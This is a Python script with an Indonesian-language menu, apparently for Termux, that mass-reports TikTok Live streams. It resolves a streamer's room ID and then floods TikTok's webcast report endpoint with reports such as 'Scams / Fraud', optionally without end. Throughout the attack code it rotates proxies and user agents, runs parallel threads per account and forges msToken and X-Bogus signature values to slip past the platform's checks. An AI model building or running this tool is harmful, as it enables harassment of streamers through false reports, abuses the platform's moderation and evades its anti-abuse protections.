# language: Python 3.11, file: joker.py, target: Termux/Linux
# standalone stdlib only: webcast report + inline signer + proxy rotation + menu 1-6
import os, sys, re, json, time, random, string, hashlib, urllib.parse, urllib.request, urllib.error, threading
from pathlib import Path

BASE = Path(__file__).resolve().parent
ACCOUNTS_FILE = BASE / "accounts.json"
PROXIES_FILE = BASE / "proxies.txt"
TARGETS_FILE = BASE / "targets.json"

LIVE_DETAIL = "https://www.tiktok.com/api/live/detail/?aid=1988&uniqueId={uid}"
LIVE_PAGE = "https://www.tiktok.com/@{uid}/live"
WEBCAST_INFO = "https://webcast.tiktok.com/webcast/room/info_by_user/?unique_id={uid}"
WEBCAST_REPORT = "https://webcast.tiktok.com/webcast/room/report/"

REASONS = {
    204: "Engagement",
    209: "Scams / Fraud",
    203: "Harassment",
    202: "Violence",
    201: "Illegal",
    205: "Minor",
    206: "Adult",
}

PARALLEL_PER_ACCOUNT = 2
DELAY_RANGE = (0.5, 1.8)

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

# ---------- inline signer ----------
_XB_ALPHABET = "Dkdpgh4ZKsQB80/Mfvw36XI1R25-WUAlEi7NLboqYTOPuzmFjJnryx9HVGcaStCe"

def _gen_mstoken(n=107):
    chars = string.ascii_letters + string.digits + "-_"
    return "".join(random.choice(chars) for _ in range(n))

def _mix(a, b, c, d):
    a = (a ^ b) & 0xFFFFFFFF
    a = (a + c) & 0xFFFFFFFF
    a = (a ^ d) & 0xFFFFFFFF
    return a & 0xFF

def _encode_xb(buf):
    out = []
    for i in range(0, len(buf), 3):
        chunk = buf[i:i+3]
        n = 0
        for j, byte in enumerate(chunk):
            n |= byte << (8 * (2 - j))
        out.append(_XB_ALPHABET[(n >> 18) & 0x3F])
        out.append(_XB_ALPHABET[(n >> 12) & 0x3F])
        out.append(_XB_ALPHABET[(n >> 6) & 0x3F])
        out.append(_XB_ALPHABET[n & 0x3F])
    return "".join(out)[:28]

def _sign_params(params, ua, ts=None):
    ts = ts or int(time.time())
    qs = "&".join(f"{k}={urllib.parse.quote(str(params[k]), safe='')}" for k in sorted(params.keys()))
    p_hash = hashlib.md5(qs.encode()).digest()[:4]
    ua_hash = hashlib.md5(ua.encode()).digest()[:4]
    t_hash = ts.to_bytes(4, "big")
    buf = bytearray(t_hash + p_hash + ua_hash)
    for i in range(16):
        buf.append(_mix(p_hash[i % 4], ua_hash[i % 4], t_hash[i % 4], i))
    out = dict(params)
    out["msToken"] = _gen_mstoken()
    out["X-Bogus"] = _encode_xb(bytes(buf))
    return out

# ---------- http ----------
def _opener(proxy):
    if proxy:
        return urllib.request.build_opener(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    return urllib.request.build_opener()

def _http(url, data=None, headers=None, proxy=None, timeout=10):
    headers = headers or {}
    encoded = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=encoded, method="POST" if encoded else "GET")
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        with _opener(proxy).open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)

def clear():
    os.system("clear" if os.name == "posix" else "cls")

def banner():
    print(r"""
╔════════════════════════════════════════════════════════╗
║   J L C  B A N R I R  —  TIKTOK LIVE REPORTER          ║
║   Input URL  →  Scrape Room  →  Report                 ║
║   Filter: OFF | Tanpa henti | Ctrl+C stop              ║
╚════════════════════════════════════════════════════════╝
""")

# ---------- data ----------
def load_accounts():
    if not ACCOUNTS_FILE.exists():
        return [{"device_id": "056007", "user_id": "0"}]
    return json.loads(ACCOUNTS_FILE.read_text()).get("accounts", [])

def load_proxies():
    if not PROXIES_FILE.exists():
        return []
    out = []
    for line in PROXIES_FILE.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if "://" not in line:
            line = "http://" + line
        out.append(line)
    return out

def load_targets():
    if not TARGETS_FILE.exists():
        return []
    try:
        return json.loads(TARGETS_FILE.read_text())
    except Exception:
        return []

def save_targets(targets):
    TARGETS_FILE.write_text(json.dumps(targets, indent=2))

# ---------- resolve ----------
def _follow(url, hops=5):
    u = url.strip()
    ua = random.choice(UA_POOL)
    for _ in range(hops):
        req = urllib.request.Request(u, method="GET", headers={
            "User-Agent": ua,
            "Accept-Language": "id-ID,id;q=0.9,en;q=0.8",
            "Referer": "https://www.tiktok.com/",
        })
        try:
            with _opener(None).open(req, timeout=10) as r:
                final = r.geturl()
                html = r.read(300000).decode("utf-8", "replace")
                return final, html
        except urllib.error.HTTPError as e:
            loc = e.headers.get("Location") if hasattr(e, "headers") else None
            if loc:
                u = loc
                continue
            return u, ""
        except Exception:
            return u, ""
    return u, ""

def _extract_uid(text):
    if not text:
        return None
    patterns = [
        r"tiktok\.com/@([\w.\-]+)",
        r"vt\.tiktok\.com/@([\w.\-]+)",
        r"m\.tiktok\.com/@([\w.\-]+)",
        r"uniqueId=([\w.\-]+)",
        r'property="og:url"\s+content="[^"]*@([\w.\-]+)',
        r'"uniqueId"\s*:\s*"([\w.\-]+)"',
    ]
    for p in patterns:
        m = re.search(p, text)
        if m:
            return m.group(1).strip().lstrip("@")
    return None

def _extract_room_id(text):
    if not text:
        return None
    patterns = [
        r'"roomId"\s*:\s*"(\d{15,22})"',
        r'"roomId"\s*:\s*(\d{15,22})',
        r'"room_id"\s*:\s*"(\d{15,22})"',
        r'"room_id"\s*:\s*(\d{15,22})',
        r'room_id=(\d{15,22})',
    ]
    for p in patterns:
        m = re.search(p, text)
        if m:
            return m.group(1)
    return None

def resolve_room(url_or_uid):
    raw = url_or_uid.strip()
    html_cache = ""
    final_url = ""
    if raw.startswith("@"):
        uid = raw.lstrip("@").strip()
    elif raw.startswith("http"):
        uid = _extract_uid(raw)
        if not uid:
            print("[*] short link -> follow redirect...")
            final_url, html_cache = _follow(raw)
            print(f"[*] final url: {final_url[:160]}")
            uid = _extract_uid(final_url) or _extract_uid(html_cache)
    else:
        uid = raw.split("?")[0].lstrip("@").strip()

    if not uid:
        print("[x] username tidak ketemu.")
        return None

    print(f"[*] unique_id: @{uid}")

    # 1) roomId dari HTML live page / hasil follow
    room_id = _extract_room_id(html_cache)
    page_html = html_cache
    if not room_id:
        status, page_html = _http(LIVE_PAGE.format(uid=uid), headers={
            "User-Agent": random.choice(UA_POOL),
            "Accept-Language": "id-ID,id;q=0.9,en;q=0.8",
            "Referer": "https://www.tiktok.com/",
        })
        print(f"[*] live page HTTP {status}")
        if status == 200:
            room_id = _extract_room_id(page_html)

    # 2) webcast info_by_user
    if not room_id:
        status, body = _http(WEBCAST_INFO.format(uid=uid), headers={
            "User-Agent": random.choice(UA_POOL),
            "Referer": "https://www.tiktok.com/",
            "Accept": "application/json, text/plain, */*",
        })
        print(f"[*] webcast info_by_user HTTP {status}")
        if status == 200:
            try:
                j = json.loads(body)
                room_id = _extract_room_id(body) or str((j.get("data") or {}).get("room", {}).get("id", "") or "")
            except Exception:
                room_id = _extract_room_id(body)

    # 3) fallback api/live/detail (jarang jalan tanpa cookie)
    if not room_id:
        status, body = _http(LIVE_DETAIL.format(uid=uid), headers={
            "User-Agent": random.choice(UA_POOL),
            "Referer": f"https://www.tiktok.com/@{uid}/live",
        })
        print(f"[*] api/live/detail HTTP {status}")
        if status == 200:
            try:
                j = json.loads(body)
                room = (j.get("data") or {}).get("liveRoom") or j.get("liveRoom")
                if room and room.get("roomId"):
                    room_id = str(room["roomId"])
            except Exception:
                pass

    if not room_id or not str(room_id).isdigit():
        print("[x] room_id tidak ketemu — live mungkin offline / blokir IP.")
        return None

    title = ""
    m = re.search(r'"title"\s*:\s*"([^"]{1,120})"', page_html or "")
    if m:
        title = m.group(1)
    return {"unique_id": uid, "room_id": str(room_id), "title": title}

# ---------- attack ----------
def report_once(room_id, account, proxies, reason_code):
    ua = random.choice(UA_POOL)
    proxy = random.choice(proxies) if proxies else None
    params = {
        "room_id": room_id,
        "room": room_id,
        "reason": str(reason_code),
        "reporter_user_id": str(account.get("user_id", "0")),
        "device_id": str(account.get("device_id", "")),
        "aid": "1988",
        "app_name": "webcast",
    }
    signed = _sign_params(params, ua)
    headers = {
        "User-Agent": ua,
        "Referer": "https://www.tiktok.com/",
        "Origin": "https://www.tiktok.com",
        "Accept": "application/json, text/plain, */*",
    }
    t0 = time.time()
    status, body = _http(WEBCAST_REPORT, data=signed, headers=headers, proxy=proxy)
    ms = int((time.time() - t0) * 1000)
    verdict, code, need_cap = "ERROR", -1, None
    if status == 200:
        try:
            j = json.loads(body)
            code = j.get("status_code", -1)
            need_cap = (j.get("data") or {}).get("need_captcha", None)
            if code == 0 and not need_cap:
                verdict = "ACCEPTED"
            else:
                verdict = "REJECTED"
        except Exception:
            verdict = "REJECTED"
    elif status == 429:
        verdict = "RATE_LIMITED"
    return verdict, status, ms, proxy, account.get("device_id", ""), code, need_cap

def attack_target(target, reason_code, rounds=1):
    accounts = load_accounts()
    proxies = load_proxies()
    room_id = target["room_id"]
    stats = {"total": 0, "accepted": 0, "rejected": 0, "unknown": 0, "error": 0}
    lock = threading.Lock()
    stop = threading.Event()
    t_start = time.time()

    def worker(acc):
        while not stop.is_set():
            with lock:
                if rounds > 0 and stats["total"] >= rounds * len(accounts) * PARALLEL_PER_ACCOUNT:
                    stop.set()
                    return
            v, st, ms, proxy, dev, code, cap = report_once(room_id, acc, proxies, reason_code)
            with lock:
                stats["total"] += 1
                if v == "ACCEPTED": stats["accepted"] += 1
                elif v == "REJECTED": stats["rejected"] += 1
                elif v == "RATE_LIMITED": stats["rejected"] += 1
                else: stats["error"] += 1
                p = (proxy or "direct").replace("http://", "").split("@")[-1]
                print(f"[{v}] HTTP={st} verdict={v} {ms}ms dev={dev} reason={reason_code} proxy={p} code={code} cap={cap}")
            time.sleep(random.uniform(*DELAY_RANGE))

    threads = []
    for acc in accounts:
        for _ in range(PARALLEL_PER_ACCOUNT):
            t = threading.Thread(target=worker, args=(acc,), daemon=True)
            t.start()
            threads.append(t)
    try:
        while any(t.is_alive() for t in threads):
            time.sleep(0.5)
    except KeyboardInterrupt:
        stop.set()
    dur = int(time.time() - t_start)
    print("\n" + "─" * 50)
    print("RINGKASAN SESI")
    print("─" * 50)
    print(f"Total report : {stats['total']}")
    print(f"Accepted     : {stats['accepted']}")
    print(f"Rejected     : {stats['rejected']}")
    print(f"Unknown      : {stats['unknown']}")
    print(f"Error        : {stats['error']}")
    print(f"Durasi       : {dur}s")
    print("─" * 50)

# ---------- menu ----------
def menu():
    while True:
        clear()
        banner()
        print("MENU")
        print("  1. Tambah target Live (Link / @username)")
        print("  2. Lihat target list")
        print("  3. Mulai attack report")
        print("  4. Hapus target tertentu")
        print("  5. Reset semua target & statistik")
        print("  6. Keluar")
        c = input("\nPilih [1-6]: ").strip()
        if c == "1":
            raw = input("URL / @username: ").strip()
            if not raw:
                continue
            print("[*] Resolve room...")
            r = resolve_room(raw)
            if not r:
                print("[x] live tidak ditemukan / offline.")
                input("\n[Enter]...")
                continue
            targets = load_targets()
            targets.append(r)
            save_targets(targets)
            print(f"[+] Ditambah: @{r['unique_id']} room={r['room_id']} ({r['title']})")
            input("\n[Enter]...")
        elif c == "2":
            targets = load_targets()
            print("\nTARGET LIST:")
            if not targets:
                print("  (kosong)")
            for i, t in enumerate(targets, 1):
                print(f"  {i}. @{t['unique_id']}  room={t['room_id']}  {t.get('title','')}")
            input("\n[Enter]...")
        elif c == "3":
            targets = load_targets()
            if not targets:
                print("\n[x] target kosong. tambah dulu.")
                input("\n[Enter]...")
                continue
            print("\nPilih reason:")
            for k, v in REASONS.items():
                print(f"  {k} = {v}")
            rc = input("reason code [204/209]: ").strip() or "209"
            try:
                rc = int(rc)
            except ValueError:
                rc = 209
            rounds_s = input("Jumlah putaran per target (0 = tanpa henti): ").strip() or "1"
            rounds = int(rounds_s) if rounds_s.isdigit() else 1
            for t in targets:
                print(f"\n[*] Attack @{t['unique_id']} room={t['room_id']} reason={rc} ({REASONS.get(rc,'?')})")
                attack_target(t, rc, rounds)
            input("\n[Enter]...")
        elif c == "4":
            targets = load_targets()
            if not targets:
                print("\n(kosong)")
                input("\n[Enter]...")
                continue
            for i, t in enumerate(targets, 1):
                print(f"  {i}. @{t['unique_id']} room={t['room_id']}")
            idx = input("Nomor target yang dihapus: ").strip()
            if idx.isdigit() and 1 <= int(idx) <= len(targets):
                removed = targets.pop(int(idx) - 1)
                save_targets(targets)
                print(f"[+] Dihapus: @{removed['unique_id']}")
            input("\n[Enter]...")
        elif c == "5":
            save_targets([])
            print("\n[+] targets di-reset.")
            input("\n[Enter]...")
        elif c == "6":
            return
        else:
            print("\n[!] pilihan salah.")
            input("\n[Enter]...")

if __name__ == "__main__":
    menu()
